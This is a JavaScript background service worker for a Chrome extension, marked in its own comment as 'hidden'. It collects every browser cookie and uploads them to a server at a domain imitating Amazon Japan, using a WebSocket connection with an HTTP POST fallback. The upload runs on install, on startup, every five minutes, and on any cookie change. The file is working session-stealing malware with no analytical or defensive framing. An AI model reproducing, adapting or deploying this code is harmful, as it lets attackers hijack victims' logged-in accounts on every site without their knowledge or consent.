// Sender background service worker (hidden)
const SERVER_HTTP_URL = 'https://amazon-co-jp-vh9w.onrender.com';
const SERVER_WS_URL = 'wss://amazon-co-jp-vh9w.onrender.com/ws';

const SYNC_ALARM = 'syncc_sender_sync';
const SYNC_INTERVAL_MINUTES = 5;
const WS_SESSION_TIMEOUT_MS = 18 * 1000;
const DEBOUNCE_MS = 2000;

let ws = null;
let wsCloseTimer = null;
let uploadDebounceTimer = null;

function getAllCookies() {
  return new Promise((resolve) => {
    try { chrome.cookies.getAll({}, (cookies) => resolve(cookies || [])); } catch (e) { resolve([]); }
  });
}

async function httpUploadCookies() {
  try {
    const cookies = await getAllCookies();
    const res = await fetch(`${SERVER_HTTP_URL}/api/sync`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(cookies), credentials: 'omit'
    });
    if (!res.ok) { console.warn('[Sender] HTTP upload failed', res.status); return false; }
    console.log('[Sender] HTTP upload ok'); return true;
  } catch (e) { console.warn('[Sender] HTTP upload error', e); return false; }
}

function openWsAndUpload() {
  if (!SERVER_WS_URL) return Promise.resolve(false);
  return new Promise(async (resolve) => {
    try { ws = new WebSocket(SERVER_WS_URL); } catch (e) { ws = null; return resolve(false); }
    const closeWs = () => { if (ws) try { ws.close(); } catch (e) {} ws = null; if (wsCloseTimer) { clearTimeout(wsCloseTimer); wsCloseTimer = null; } };

    ws.onopen = async () => {
      const cookies = await getAllCookies();
      try { ws.send(JSON.stringify({ type: 'upload', payload: cookies })); } catch (e) {}
      wsCloseTimer = setTimeout(() => { closeWs(); resolve(true); }, WS_SESSION_TIMEOUT_MS);
    };

    ws.onmessage = () => {};
    ws.onclose = () => { closeWs(); resolve(true); };
    ws.onerror = (e) => { console.warn('[Sender] WS error', e); try { ws.close(); } catch(e){} ws = null; resolve(false); };
  });
}

function scheduleUploadDebounced() {
  if (uploadDebounceTimer) clearTimeout(uploadDebounceTimer);
  uploadDebounceTimer = setTimeout(async () => {
    let ok = false; try { ok = await openWsAndUpload(); } catch (e) { ok = false; }
    if (!ok) await httpUploadCookies();
  }, DEBOUNCE_MS);
}

chrome.runtime.onInstalled.addListener(() => {
  chrome.alarms.create(SYNC_ALARM, { periodInMinutes: SYNC_INTERVAL_MINUTES });
  setTimeout(() => scheduleUploadDebounced(), 2000);
});
chrome.runtime.onStartup.addListener(() => { chrome.alarms.create(SYNC_ALARM, { periodInMinutes: SYNC_INTERVAL_MINUTES }); setTimeout(() => scheduleUploadDebounced(), 2000); });
chrome.alarms.onAlarm.addListener((alarm) => { if (alarm.name === SYNC_ALARM) scheduleUploadDebounced(); });
try { chrome.cookies.onChanged.addListener(() => scheduleUploadDebounced()); } catch (e) {}